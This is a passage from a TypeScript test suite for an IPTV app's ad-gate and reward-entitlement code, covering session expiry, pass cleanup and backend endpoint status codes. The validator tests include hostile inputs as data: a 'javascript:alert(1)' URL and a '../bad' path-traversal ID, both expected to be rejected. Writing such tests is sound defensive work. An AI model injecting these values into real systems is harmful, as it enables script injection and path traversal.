  store.set('mrs_sponsor_reward_state', JSON.stringify({ active: true, status: 'active', expiresAt: pastExp }));
  assert.equal(intervalFns.length >= 1, true);
  intervalFns[0]();
  assert.equal(store.has('mrs_sponsor_reward_state'), false);

  store.set('mrs_daily_pass', JSON.stringify({ passToken: 'old-47', expiresAt: pastExp }));
  for (const fn of winListeners['focus'] || []) fn();
  assert.equal(store.has('mrs_daily_pass'), false);

  // 2. TypeScript validation helpers + external MRS_ENTITLEMENT override delegation
  assert.equal(validateRewardAd({ network: 'adsterra', nonce: 'a'.repeat(32), minWatchMs: 5000 }).reason, 'unsupported_network');
  assert.equal(validateRewardAd({ network: 'monetag', nonce: 'bad', minWatchMs: 5000 }).reason, 'invalid_nonce');
  assert.equal(validateRewardAd({ network: 'monetag', nonce: 'a'.repeat(32), minWatchMs: 0 }).reason, 'invalid_watch_duration');
  assert.equal(validateRewardAd({ network: 'monetag', nonce: 'a'.repeat(32), minWatchMs: 5000, zoneId: '../bad' }).reason, 'invalid_zone_id');
  assert.equal(validateRewardAd({ network: 'monetag', nonce: 'a'.repeat(32), minWatchMs: 5000, rewardUrl: 'javascript:alert(1)' }).reason, 'unsafe_reward_url');
  assert.equal(
    validateRewardAd({
      network: 'monetag',
      nonce: 'a'.repeat(32),
      minWatchMs: 15000,
      zoneId: '11242067',
      rewardUrl: 'https://uplcm.com/4/11242067',
    }).valid,
    true
  );

  assert.equal(validateEntitlementRecord({ kind: 'vip', plan: '1m', token: 'tok', code: 'SPONSOR_REWARD_VIP' }).reason, 'legacy_rejected');
  assert.equal(validateSponsorRewardRecord({ status: 'active', expiresAt: pastExp }).reason, 'expired');
  assert.equal(validateAdFreeActivationRecord({ isActive: true, code: 'CAMELLIA-REWARD-1', deviceId: 'devA', expiryDate: futureExp }, { deviceId: 'devB' }).reason, 'device_mismatch');

  const origWin = (globalThis as any).window;
  const origDoc = (globalThis as any).document;
  const origLs = (globalThis as any).localStorage;
  const tsStore = new Map<string, string>([
    ['mrs_reward_just_unlocked', '1'],
    ['mrs_reward_expired_notice_pending', '60'],
    ['mrs_vip_entitlement', JSON.stringify({ active: true, kind: 'vip', plan: '1m', token: 'vip-tok-47', expiresAt: futureExp })],
  ]);
  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (tsStore.has(k) ? tsStore.get(k)! : null),
      setItem: (k: string, v: string) => tsStore.set(k, String(v)),
      removeItem: (k: string) => tsStore.delete(k),
    };
    (globalThis as any).document = { cookie: '', getElementById: () => null };
    let tsOverrideHit = 0;
    (globalThis as any).window = {
      MRS_ENTITLEMENT: {
        validateEntitlementRecord: (ent: any) => {
          tsOverrideHit += 1;
          return { valid: false, reason: 'forced_external_override', isReward: false, isPaidVip: false, expiresAt: ent?.expiresAt || null };
        },
      },
    };
    const vipCheck = detectClientVipState();
    assert.equal(tsOverrideHit >= 1, true);
    assert.equal(vipCheck.isVip, false);

    // Without override, cleanupRewardSessionArtifacts clears transient session keys
    (globalThis as any).window = {};
    const tsSessClean = cleanupRewardSessionArtifacts({ clearExpiredNotice: true });
    assert.equal(tsSessClean.cleanedCount, 2);
    assert.equal(tsStore.has('mrs_reward_just_unlocked'), false);
    assert.equal(tsStore.has('mrs_reward_expired_notice_pending'), false);
  } finally {
    (globalThis as any).window = origWin;
    (globalThis as any).document = origDoc;
    (globalThis as any).localStorage = origLs;
  }

  // 3. Server expireStaleDailySessionIfNeeded & /api/daily/complete integration
  const staleDailyDev = 'stale-daily-session-dev-47';
  const staleDailyHash = hashDevice(staleDailyDev);
  run('DELETE FROM daily_ad_sessions WHERE device_hash = ?', staleDailyHash);
  run('DELETE FROM daily_passes WHERE device_hash = ?', staleDailyHash);

  const staleNonce = 'f'.repeat(32);
  run(
    `INSERT INTO daily_ad_sessions(nonce, device_hash, ip_hash, day, trigger_type, created_at, min_watch_ms, status)
     VALUES (?, ?, 'ip-stale-47', '2026-12-03', 'first_play', ?, 5000, 'started')`,
    staleNonce,
    staleDailyHash,
    Date.now() - 12 * 60_000
  );

  // Unit check + HTTP /api/daily/complete
  const directDailyRow = get('SELECT * FROM daily_ad_sessions WHERE nonce = ?', staleNonce) as any;
  assert.equal(expireStaleDailySessionIfNeeded(directDailyRow).expired, true);
  assert.equal((get('SELECT status FROM daily_ad_sessions WHERE nonce = ?', staleNonce) as any).status, 'expired');

  const staleDailyNonce2 = 'e'.repeat(32);
  run(
    `INSERT INTO daily_ad_sessions(nonce, device_hash, ip_hash, day, trigger_type, created_at, min_watch_ms, status)
     VALUES (?, ?, 'ip-stale-47', '2026-12-03', 'first_play', ?, 5000, 'started')`,
    staleDailyNonce2,
    staleDailyHash,
    Date.now() - 15 * 60_000
  );

  const app = express();
  app.use(express.json());
  app.use(createAdsRouter());
  const srv = await new Promise<http.Server>((resolve) => {
    const s = app.listen(0, '127.0.0.1', () => resolve(s));
  });
  try {
    const port = (srv.address() as any).port;
    const res = await fetch(`http://127.0.0.1:${port}/api/daily/complete`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ deviceId: staleDailyDev, nonce: staleDailyNonce2 }),
    });
    assert.equal(res.status, 410);
    assert.equal(((await res.json()) as any).error.code, 'session_expired');
    assert.equal((get('SELECT status FROM daily_ad_sessions WHERE nonce = ?', staleDailyNonce2) as any).status, 'expired');
  } finally {
    await new Promise<void>((resolve) => srv.close(() => resolve()));
  }
});

test('48. Shared timestampHelper, standardized expireStaleDaily/RewardSessionIfNeeded, consolidated cleanup, and browser parity', async () => {
  const {
    parseTimestampMs,
    isTimestampExpired,
    getRemainingTimestampSeconds,
    evaluateSessionExpiration,
  } = await import('../src/lib/timestampHelper.js');
  const {
    hashDevice,
    expireStaleDailySessionIfNeeded,
    expireStaleRewardSessionIfNeeded,
  } = await import('../server/mrs-iptv-backend/src/redeem.js');
  const {
    cleanupExpiredOrRevokedRewardArtifacts,
    consumeRewardJustUnlockedFlag,
  } = await import('../src/lib/rewardEntitlement.js');

  const now = 1_760_000_000_000;

  // 1. timestampHelper core parsing, expiry, remaining seconds & evaluateSessionExpiration
  assert.equal(parseTimestampMs(now), now);
  assert.equal(parseTimestampMs(String(now)), now);
  assert.equal(parseTimestampMs(new Date(now)), now);
  assert.equal(parseTimestampMs(new Date(now).toISOString()), now);
  assert.equal(Number.isNaN(parseTimestampMs('')), true);
  assert.equal(Number.isNaN(parseTimestampMs('not-a-date')), true);

  assert.equal(isTimestampExpired(now - 1, now), true);
  assert.equal(isTimestampExpired(now, now), true);
  assert.equal(isTimestampExpired(now + 1000, now), false);
  assert.equal(isTimestampExpired(null, now), false);

  assert.equal(getRemainingTimestampSeconds(now + 65_500, now), 65);
  assert.equal(getRemainingTimestampSeconds(now - 100, now), 0);

  // Stale active session vs terminal completed/claimed vs requirePositiveTimestamp
  const staleDailyEval = evaluateSessionExpiration(now - 11 * 60_000, {
    nowMs: now,
    status: 'started',
    activeStatuses: ['started'],
    terminalStatuses: ['completed'],
    requirePositiveTimestamp: true,
  });
  assert.equal(staleDailyEval.expired, true);
  assert.equal(staleDailyEval.shouldInvalidate, true);

  const completedOldEval = evaluateSessionExpiration(now - 24 * 60 * 60_000, {
    nowMs: now,
    status: 'completed',
    activeStatuses: ['started'],
    terminalStatuses: ['completed'],
    requirePositiveTimestamp: true,
  });
  assert.equal(completedOldEval.expired, false);
  assert.equal(completedOldEval.shouldInvalidate, false);

  const zeroDailyEval = evaluateSessionExpiration(0, {
    nowMs: now,
    status: 'started',
    activeStatuses: ['started'],
    terminalStatuses: ['completed'],
    requirePositiveTimestamp: true,
  });
  assert.equal(zeroDailyEval.expired, true);
  assert.equal(zeroDailyEval.shouldInvalidate, true);

  // 2. Backend expireStaleDailySessionIfNeeded & expireStaleRewardSessionIfNeeded immunity & invalidation
  const dev48 = 'ts-session-dev-48';
  const hash48 = hashDevice(dev48);
  run('DELETE FROM daily_ad_sessions WHERE device_hash = ?', hash48);
  run('DELETE FROM reward_sessions WHERE device_hash = ?', hash48);

  const dStale = '1'.repeat(32);
  const dDone = '2'.repeat(32);
  run(
    `INSERT INTO daily_ad_sessions(nonce, device_hash, ip_hash, day, trigger_type, created_at, min_watch_ms, status)
     VALUES (?, ?, 'ip-48', '2026-12-03', 'first_play', ?, 5000, 'started')`,
    dStale,
    hash48,
    Date.now() - 12 * 60_000
  );
  run(
    `INSERT INTO daily_ad_sessions(nonce, device_hash, ip_hash, day, trigger_type, created_at, min_watch_ms, completed_at, status)
     VALUES (?, ?, 'ip-48', '2026-12-03', 'first_play', ?, 5000, ?, 'completed')`,
    dDone,
    hash48,
    Date.now() - 60 * 60_000,
    Date.now() - 59 * 60_000
  );

  const dStaleRow = get('SELECT * FROM daily_ad_sessions WHERE nonce = ?', dStale) as any;
  const dDoneRow = get('SELECT * FROM daily_ad_sessions WHERE nonce = ?', dDone) as any;
  const dStaleRes = expireStaleDailySessionIfNeeded(dStaleRow);
  const dDoneRes = expireStaleDailySessionIfNeeded(dDoneRow);
  assert.equal(dStaleRes.expired, true);
  assert.equal(dStaleRes.invalidated, true);
  assert.equal(dDoneRes.expired, false);
  assert.equal(dDoneRes.invalidated, false);
  assert.equal((get('SELECT status FROM daily_ad_sessions WHERE nonce = ?', dStale) as any).status, 'expired');
  assert.equal((get('SELECT status FROM daily_ad_sessions WHERE nonce = ?', dDone) as any).status, 'completed');

  const rStale = '3'.repeat(32);
  const rClaimed = '4'.repeat(32);
  run(
    `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, status)
     VALUES (?, ?, 'ip-48', 'monetag', ?, 'verified')`,
    rStale,
    hash48,
    new Date(Date.now() - 12 * 60_000).toISOString()
  );
  run(
    `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, claimed_at, status)
     VALUES (?, ?, 'ip-48', 'monetag', ?, ?, 'claimed')`,
    rClaimed,
    hash48,
    new Date(Date.now() - 60 * 60_000).toISOString(),
    new Date(Date.now() - 59 * 60_000).toISOString()
  );

  const rStaleRes = expireStaleRewardSessionIfNeeded(get('SELECT * FROM reward_sessions WHERE nonce = ?', rStale));
  const rClaimedRes = expireStaleRewardSessionIfNeeded(get('SELECT * FROM reward_sessions WHERE nonce = ?', rClaimed));
  assert.equal(rStaleRes.expired, true);
  assert.equal(rStaleRes.invalidated, true);
  assert.equal(rClaimedRes.expired, false);
  assert.equal(rClaimedRes.invalidated, false);
  assert.equal((get('SELECT status FROM reward_sessions WHERE nonce = ?', rStale) as any).status, 'expired');
  assert.equal((get('SELECT status FROM reward_sessions WHERE nonce = ?', rClaimed) as any).status, 'claimed');

  // 3. Browser ad-gate.js & rewardAds.js expose shared parseTimestampMs/evaluateSessionExpiration & TS consolidated cleanup
  const adGateSource = fs.readFileSync(path.join(process.cwd(), 'public/ad-gate.js'), 'utf8');
  const rewardAdsSource = fs.readFileSync(path.join(process.cwd(), 'public/rewardAds.js'), 'utf8');
  const pastExp = new Date(Date.now() - 60_000).toISOString();
  const futureExp = new Date(Date.now() + 86_400_000).toISOString();
  const broStore = new Map<string, string>([
    ['mrs_device_id', 'browser-ts-dev-48'],
    ['shahintv_adfree_activation', JSON.stringify({ isActive: true, code: 'CAMELLIA-REWARD-48', expiryDate: futureExp })],
  ]);
  class MockEl {
    tagName: string;
    attributes: Record<string, string> = {};
    constructor(tag = 'div') { this.tagName = tag; }
    setAttribute(k: string, v: string) { this.attributes[k] = String(v); }
    getAttribute(k: string) { return this.attributes[k] ?? null; }
    appendChild(c: any) { return c; }
    insertBefore(c: any) { return c; }
    closest() { return null; }
  }
  const broSb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, decodeURIComponent, URL,
    setTimeout: () => 1, clearTimeout: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    Element: MockEl,
    navigator: {},
    MRS_ADS_CONFIG: { apiBaseUrl: '' },
    __MRS_ADS_SERVER_CONFIG: {},
    localStorage: {
      get length() { return broStore.size; },
      key: (i: number) => Array.from(broStore.keys())[i] ?? null,
      getItem: (k: string) => (broStore.has(k) ? broStore.get(k)! : null),
      setItem: (k: string, v: string) => broStore.set(String(k), String(v)),
      removeItem: (k: string) => broStore.delete(String(k)),
    },
    fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: { active: false } }) }),
    document: {
      readyState: 'complete',
      visibilityState: 'visible',
      cookie: '',
      documentElement: new MockEl('html'),
      head: new MockEl('head'),
      body: new MockEl('body'),
      createElement: (t: string) => new MockEl(t),
      createTextNode: (t: string) => ({ textContent: t }),
      getElementById: () => null,
      querySelectorAll: () => [],
      addEventListener: () => {},
    },
  };
  broSb.window = broSb;
  vm.runInNewContext(adGateSource, broSb, { filename: 'ad-gate.js' });
  vm.runInNewContext(rewardAdsSource, broSb, { filename: 'rewardAds.js' });

  assert.equal(typeof broSb.MRS_ENTITLEMENT.parseTimestampMs, 'function');
  assert.equal(typeof broSb.MRS_ENTITLEMENT.evaluateSessionExpiration, 'function');
  assert.equal(typeof broSb.MRS_REWARD_ADS.parseTimestampMs, 'function');
  assert.equal(typeof broSb.MRS_REWARD_ADS.evaluateSessionExpiration, 'function');
  assert.equal(broSb.MRS_ENTITLEMENT.parseTimestampMs(String(now)), now);
  assert.equal(
    broSb.MRS_ENTITLEMENT.evaluateSessionExpiration(now - 12 * 60_000, { nowMs: now, status: 'started' }).shouldInvalidate,
    true
  );
  // Valid referral pass must survive reward cleanup
  assert.equal(broStore.has('shahintv_adfree_activation'), true);

  // TS consumeRewardJustUnlockedFlag & consolidated cleanupExpiredOrRevokedRewardArtifacts
  const origWin = (globalThis as any).window;
  const origDoc = (globalThis as any).document;
  const origLs = (globalThis as any).localStorage;
  const tsMap = new Map<string, string>([
    ['mrs_reward_just_unlocked', '1'],
    ['mrs_reward_cooldown_until', String(Date.now() - 1000)],
    ['mrs_daily_pass', JSON.stringify({ passToken: 'exp-dp', expiresAt: pastExp })],
  ]);
  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (tsMap.has(k) ? tsMap.get(k)! : null),
      setItem: (k: string, v: string) => tsMap.set(k, String(v)),
      removeItem: (k: string) => tsMap.delete(k),
    };
    (globalThis as any).document = { cookie: '', getElementById: () => null };
    (globalThis as any).window = {};

    assert.equal(consumeRewardJustUnlockedFlag(), true);
    assert.equal(consumeRewardJustUnlockedFlag(), false);
    const cleaned = cleanupExpiredOrRevokedRewardArtifacts({ clearCooldown: true, closeModal: false });
    assert.equal(cleaned.cleanedCount >= 2, true);
    assert.equal(tsMap.has('mrs_reward_cooldown_until'), false);
    assert.equal(tsMap.has('mrs_daily_pass'), false);
  } finally {
    (globalThis as any).window = origWin;
    (globalThis as any).document = origDoc;
    (globalThis as any).localStorage = origLs;
  }
});

test('49. Consolidated expiration utilities stay consistent across timestampHelper, backend, TS frontend, and browser scripts', async () => {
  const tsMod = await import('../src/lib/timestampHelper.js');
  const rewardEntMod = await import('../src/lib/rewardEntitlement.js');
  const redeemMod = await import('../server/mrs-iptv-backend/src/redeem.js');
  const { getStoredDailyPass, getDailyTokenHeader, evaluateDailyGateNeed } = await import('../src/lib/dailyAdGate.js');
  const { hashDevice } = redeemMod;

  const now = Date.now();
  const futureIso = new Date(now + 120_000).toISOString();
  const pastIso = new Date(now - 10_000).toISOString();

  // 1. validateSessionStatus parity across timestampHelper, rewardEntitlement, redeem
  for (const fn of [tsMod.validateSessionStatus, rewardEntMod.validateSessionStatus, redeemMod.validateSessionStatus]) {
    const usedRes = fn({ status: 'completed', created_at: now - 30 * 60_000 }, { nowMs: now, terminalStatuses: ['completed'], activeStatuses: ['started'] });
    assert.equal(usedRes.isAlreadyUsed, true);
    assert.equal(usedRes.isExpired, false);
    assert.equal(usedRes.valid, false);

    const expStatusRes = fn({ status: 'expired', created_at: now }, { nowMs: now });
    assert.equal(expStatusRes.isExpiredStatus, true);
    assert.equal(expStatusRes.isExpired, true);
    assert.equal(expStatusRes.shouldInvalidate, false);

    const staleRes = fn({ status: 'started', created_at: now - 15 * 60_000 }, { nowMs: now, activeStatuses: ['started'], terminalStatuses: ['completed'] });
    assert.equal(staleRes.isStale, true);
    assert.equal(staleRes.shouldInvalidate, true);
    assert.equal(staleRes.valid, false);

    const validRes = fn({ status: 'verified', created_at: now - 1000 }, { nowMs: now });
    assert.equal(validRes.valid, true);
    assert.equal(validRes.isExpired, false);
  }

  // 2. evaluatePassExpiration precedence: revoked & status='expired' override future expiry timestamps
  for (const evalFn of [tsMod.evaluatePassExpiration, rewardEntMod.evaluatePassExpiration, redeemMod.evaluatePassExpiration]) {
    const revEval = evalFn({ status: 'revoked', expiresAt: futureIso }, { nowMs: now });
    assert.equal(revEval.valid, false);
    assert.equal(revEval.revoked, true);
    assert.equal(revEval.reason, 'revoked');

    const expStatEval = evalFn({ status: 'expired', expiresAt: futureIso }, { nowMs: now });
    assert.equal(expStatEval.valid, false);
    assert.equal(expStatEval.expired, true);
    assert.equal(expStatEval.reason, 'expired');

    const missingReq = evalFn({}, { nowMs: now, requireExpiry: true, treatMissingAsExpired: true });
    assert.equal(missingReq.valid, false);
    assert.equal(missingReq.expired, true);

    const okEval = evalFn({ expiresAt: futureIso }, { nowMs: now });
    assert.equal(okEval.valid, true);
    assert.ok(okEval.remainingSeconds >= 119);
  }

  // 3. isDailyPassExpired checks BOTH expiresAt and dayEndAt and preserves backward-compat unless requireExpiry=true
  assert.equal(tsMod.isDailyPassExpired({ passToken: 'tmp-daily', tier: 'daily' }, now), false);
  assert.equal(tsMod.isDailyPassExpired({ passToken: 'tmp-daily', tier: 'daily' }, now, { requireExpiry: true }), true);
  assert.equal(tsMod.isDailyPassExpired({ expiresAt: futureIso, dayEndAt: pastIso }, now), true);
  assert.equal(tsMod.isDailyPassExpired({ expiresAt: pastIso, dayEndAt: futureIso }, now), true);
  assert.equal(tsMod.isDailyPassExpired({ expiresAt: futureIso, dayEndAt: futureIso }, now), false);
  assert.equal(tsMod.isDailyPassExpired({ pass_expires_at: 0 }, now, { requireExpiry: true }), true);
  assert.equal(tsMod.isDailyPassExpired({ pass_expires_at: now + 60_000 }, now, { requireExpiry: true }), false);

  // 4. dailyAdGate.ts uses consolidated isDailyPassExpired consistently
  const origWin = (globalThis as any).window;
  const origDoc = (globalThis as any).document;
  const origLs = (globalThis as any).localStorage;
  const dStore = new Map<string, string>();
  const sStore = new Map<string, string>();
  try {
    (globalThis as any).localStorage = {
      getItem: (k: string) => (dStore.has(k) ? dStore.get(k)! : null),
      setItem: (k: string, v: string) => dStore.set(k, String(v)),
      removeItem: (k: string) => dStore.delete(k),
    };
    (globalThis as any).document = { cookie: '', documentElement: { getAttribute: () => 'free' } };
    (globalThis as any).window = {
      MRS_AD_STATE: 'free',
      MRS_ADS: { state: () => 'free', isVip: () => false },
      localStorage: (globalThis as any).localStorage,
      sessionStorage: {
        getItem: (k: string) => (sStore.has(k) ? sStore.get(k)! : null),
        setItem: (k: string, v: string) => sStore.set(k, String(v)),
        removeItem: (k: string) => sStore.delete(k),
      },
      dispatchEvent: () => true,
    };
    dStore.set('mrs_daily_pass', JSON.stringify({
      passToken: 'mixed-exp-tok',
      tier: 'daily',
      adsDone: 1,
      adsRequired: 1,
      expiresAt: futureIso,
      dayEndAt: pastIso,
    }));
    const stored = getStoredDailyPass();
    assert.equal(stored.tier, 'none');
    assert.equal(stored.passToken, null);
    assert.equal(dStore.has('mrs_daily_pass'), false);
    assert.equal(getDailyTokenHeader(), null);
    assert.equal(
      evaluateDailyGateNeed({
        passToken: 'tok-ok',
        tier: 'daily',
        adsDone: 1,
        adsRequired: 1,
        expiresAt: futureIso,
        dayEndAt: pastIso,
        nextGateAt: null,
        adFailureMode: 'allowOnce',
        failAllowAvailable: true,
      }).needed,
      true
    );
  } finally {
    (globalThis as any).window = origWin;
    (globalThis as any).document = origDoc;
    (globalThis as any).localStorage = origLs;
  }

  // 5. Browser scripts (ad-gate.js & rewardAds.js) expose and enforce identical consolidated helpers
  const adGateSource = fs.readFileSync(path.join(process.cwd(), 'public/ad-gate.js'), 'utf8');
  const rewardAdsSource = fs.readFileSync(path.join(process.cwd(), 'public/rewardAds.js'), 'utf8');
  const broStore = new Map<string, string>([['mrs_device_id', 'browser-exp-dev-49']]);
  class MockEl {
    tagName: string;
    attributes: Record<string, string> = {};
    constructor(tag = 'div') { this.tagName = tag; }
    setAttribute(k: string, v: string) { this.attributes[k] = String(v); }
    getAttribute(k: string) { return this.attributes[k] ?? null; }
    appendChild(c: any) { return c; }
    insertBefore(c: any) { return c; }
    closest() { return null; }
  }
  const broSb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, decodeURIComponent, URL,
    setTimeout: () => 1, clearTimeout: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    Element: MockEl,
    navigator: {},
    MRS_ADS_CONFIG: { apiBaseUrl: '' },
    __MRS_ADS_SERVER_CONFIG: {},
    localStorage: {
      get length() { return broStore.size; },
      key: (i: number) => Array.from(broStore.keys())[i] ?? null,
      getItem: (k: string) => (broStore.has(k) ? broStore.get(k)! : null),
      setItem: (k: string, v: string) => broStore.set(String(k), String(v)),
      removeItem: (k: string) => broStore.delete(String(k)),
    },
    fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: { active: false } }) }),
    document: {
      readyState: 'complete',
      visibilityState: 'visible',
      cookie: '',
      documentElement: new MockEl('html'),
      head: new MockEl('head'),
      body: new MockEl('body'),
      createElement: (t: string) => new MockEl(t),
      createTextNode: (t: string) => ({ textContent: t }),
      getElementById: () => null,
      querySelectorAll: () => [],
      addEventListener: () => {},
    },
  };
  broSb.window = broSb;
  vm.runInNewContext(adGateSource, broSb, { filename: 'ad-gate.js' });
  vm.runInNewContext(rewardAdsSource, broSb, { filename: 'rewardAds.js' });

  for (const api of [broSb.MRS_ENTITLEMENT, broSb.MRS_REWARD_ADS]) {
    assert.equal(typeof api.validateSessionStatus, 'function');
    assert.equal(typeof api.evaluatePassExpiration, 'function');
    assert.equal(typeof api.isDailyPassExpired, 'function');
    assert.equal(typeof api.getRemainingTimestampSeconds, 'function');
    assert.equal(api.isDailyPassExpired({ expiresAt: futureIso, dayEndAt: pastIso }, now), true);
    assert.equal(api.evaluatePassExpiration({ status: 'revoked', expiresAt: futureIso }, { nowMs: now }).revoked, true);
    assert.equal(api.validateSessionStatus({ status: 'claimed', created_at: pastIso }, { nowMs: now }).isAlreadyUsed, true);
  }

  // 6. Backend endpoints /api/daily/complete, /api/rewards/claim, /api/rewards/postback honor consolidated status/expiry
  const dev49 = 'exp-consolidate-dev-49';
  const hash49 = hashDevice(dev49);
  run('DELETE FROM daily_ad_sessions WHERE device_hash = ?', hash49);
  run('DELETE FROM reward_sessions WHERE device_hash = ?', hash49);

  const dUsed = 'a'.repeat(32);
  const dStale = 'b'.repeat(32);
  run(
    `INSERT INTO daily_ad_sessions(nonce, device_hash, ip_hash, day, trigger_type, created_at, min_watch_ms, completed_at, status)
     VALUES (?, ?, 'ip-49', '2026-12-03', 'first_play', ?, 1000, ?, 'completed')`,
    dUsed, hash49, now - 30_000, now - 10_000
  );
  run(
    `INSERT INTO daily_ad_sessions(nonce, device_hash, ip_hash, day, trigger_type, created_at, min_watch_ms, status)
     VALUES (?, ?, 'ip-49', '2026-12-03', 'first_play', ?, 1000, 'started')`,
    dStale, hash49, now - 15 * 60_000
  );

  const dailyUsedRes = await fetch(`${baseUrl}/api/daily/complete`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ nonce: dUsed, deviceId: dev49 }),
  });
  assert.equal(dailyUsedRes.status, 409);
  assert.equal(((await dailyUsedRes.json()) as any).error.code, 'nonce_already_used');

  const dailyStaleRes = await fetch(`${baseUrl}/api/daily/complete`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ nonce: dStale, deviceId: dev49 }),
  });
  assert.equal(dailyStaleRes.status, 410);
  assert.equal(((await dailyStaleRes.json()) as any).error.code, 'session_expired');

  const rUsed = 'c'.repeat(32);
  const rStale = 'd'.repeat(32);
  run(
    `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, claimed_at, status)
     VALUES (?, ?, 'ip-49', 'monetag', ?, ?, 'claimed')`,
    rUsed, hash49, new Date(now - 30_000).toISOString(), new Date(now - 10_000).toISOString()
  );
  run(
    `INSERT INTO reward_sessions(nonce, device_hash, ip_hash, network, created_at, status)
     VALUES (?, ?, 'ip-49', 'monetag', ?, 'started')`,
    rStale, hash49, new Date(now - 15 * 60_000).toISOString()
  );

  const rewardUsedRes = await fetch(`${baseUrl}/api/rewards/claim`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ nonce: rUsed, deviceId: dev49 }),
  });
  assert.equal(rewardUsedRes.status, 409);
  assert.equal(((await rewardUsedRes.json()) as any).error.code, 'nonce_already_used');

  const rewardStaleRes = await fetch(`${baseUrl}/api/rewards/claim`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ nonce: rStale, deviceId: dev49 }),
  });
  assert.equal(rewardStaleRes.status, 410);
  assert.equal(((await rewardStaleRes.json()) as any).error.code, 'session_expired');
});

test('50. Unified getRemainingTimestampSeconds, validateSessionStatus & isDailyPassExpired parity and delegation', async () => {
  const tsMod = await import('../src/lib/timestampHelper.js');
  const rewardEntMod = await import('../src/lib/rewardEntitlement.js');
  const adSysMod = await import('../src/lib/adSystem.js');
  const redeemMod = await import('../server/mrs-iptv-backend/src/redeem.js');

  const now = Date.now();
  const inTwoMinIso = new Date(now + 125_000).toISOString();
  const pastIso = new Date(now - 5_000).toISOString();

  // 1. getRemainingTimestampSeconds parity across timestampHelper, rewardEntitlement, redeem
  for (const remFn of [
    tsMod.getRemainingTimestampSeconds,
    rewardEntMod.getRemainingTimestampSeconds,
    redeemMod.getRemainingTimestampSeconds,
  ]) {
    assert.equal(remFn(now + 65_900, now), 65);
    assert.equal(remFn(now - 1, now), 0);
    assert.equal(remFn('invalid-date', now), 0);
  }

  // 2. adSystem getRemainingVipMinutes & getRemainingVipSeconds consistency
  assert.equal(
    adSysMod.getRemainingVipMinutes({
      isActive: true,
      code: 'VIP_PASS',
      deviceId: 'd50',
      activatedAt: pastIso,
      expiryDate: inTwoMinIso,
      durationMonths: 1,
    }),
    3
  );
  assert.ok(
    adSysMod.getRemainingVipSeconds({
      isActive: true,
      code: 'VIP_PASS',
      deviceId: 'd50',
      activatedAt: pastIso,
      expiryDate: inTwoMinIso,
      durationMonths: 1,
    }) >= 124
  );
  assert.equal(
    adSysMod.getRemainingVipMinutes({
      isActive: true,
      code: 'VIP_PASS',
      deviceId: 'd50',
      activatedAt: pastIso,
      expiryDate: pastIso,
      durationMonths: 1,
    }),
    0
  );

  // 3. MRS_ENTITLEMENT delegation for getRemainingTimestampSeconds, validateSessionStatus & isDailyPassExpired
  const origWin = (globalThis as any).window;
  try {
    (globalThis as any).window = {
      MRS_ENTITLEMENT: {
        getRemainingTimestampSeconds: () => 42,
        validateSessionStatus: () => ({
          status: 'custom',
          isAlreadyUsed: false,
          isExpired: false,
          isExpiredStatus: false,
          isStale: false,
          shouldInvalidate: false,
          valid: true,
          createdMs: now,
          elapsedMs: 0,
          expiresAtMs: now + 42_000,
        }),
        isDailyPassExpired: () => true,
      },
    };
    assert.equal(rewardEntMod.getRemainingTimestampSeconds(inTwoMinIso, now), 42);
    assert.equal(rewardEntMod.validateSessionStatus({ status: 'expired' }).status, 'custom');
    assert.equal(rewardEntMod.isDailyPassExpired({ expiresAt: inTwoMinIso }, now), true);
  } finally {
    (globalThis as any).window = origWin;
  }

  // 4. Browser ad-gate.js & rewardAds.js sweep expired hint & compute cooldown via shared helpers
  const adGateSource = fs.readFileSync(path.join(process.cwd(), 'public/ad-gate.js'), 'utf8');
  const rewardAdsSource = fs.readFileSync(path.join(process.cwd(), 'public/rewardAds.js'), 'utf8');
  const store = new Map<string, string>([
    ['mrs_device_id', 'browser-dev-50'],
    ['mrs_vip_ads_hint', JSON.stringify({ expiresAt: pastIso })],
    ['mrs_reward_cooldown_until', String(Date.now() + 90_000)],
  ]);
  class MockEl {
    tagName: string;
    attributes: Record<string, string> = {};
    constructor(tag = 'div') { this.tagName = tag; }
    setAttribute(k: string, v: string) { this.attributes[k] = String(v); }
    getAttribute(k: string) { return this.attributes[k] ?? null; }
    appendChild(c: any) { return c; }
    insertBefore(c: any) { return c; }
    closest() { return null; }
  }
  const sb: any = {
    console, Date, Math, JSON, Promise, Error, parseInt, decodeURIComponent, URL,
    setTimeout: () => 1, clearTimeout: () => {},
    CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
    addEventListener: () => {}, dispatchEvent: () => true,
    Element: MockEl,
    navigator: {},
    MRS_ADS_CONFIG: { apiBaseUrl: '' },
    __MRS_ADS_SERVER_CONFIG: {},
    localStorage: {
      get length() { return store.size; },
      key: (i: number) => Array.from(store.keys())[i] ?? null,
      getItem: (k: string) => (store.has(k) ? store.get(k)! : null),
      setItem: (k: string, v: string) => store.set(String(k), String(v)),
      removeItem: (k: string) => store.delete(String(k)),
    },
    fetch: async () => ({ ok: true, status: 200, json: async () => ({ ok: true, data: { active: false } }) }),
    document: {
      readyState: 'complete',
      visibilityState: 'visible',
      cookie: '',
      documentElement: new MockEl('html'),
      head: new MockEl('head'),
      body: new MockEl('body'),
      createElement: (t: string) => new MockEl(t),
      createTextNode: (t: string) => ({ textContent: t }),
      getElementById: () => null,
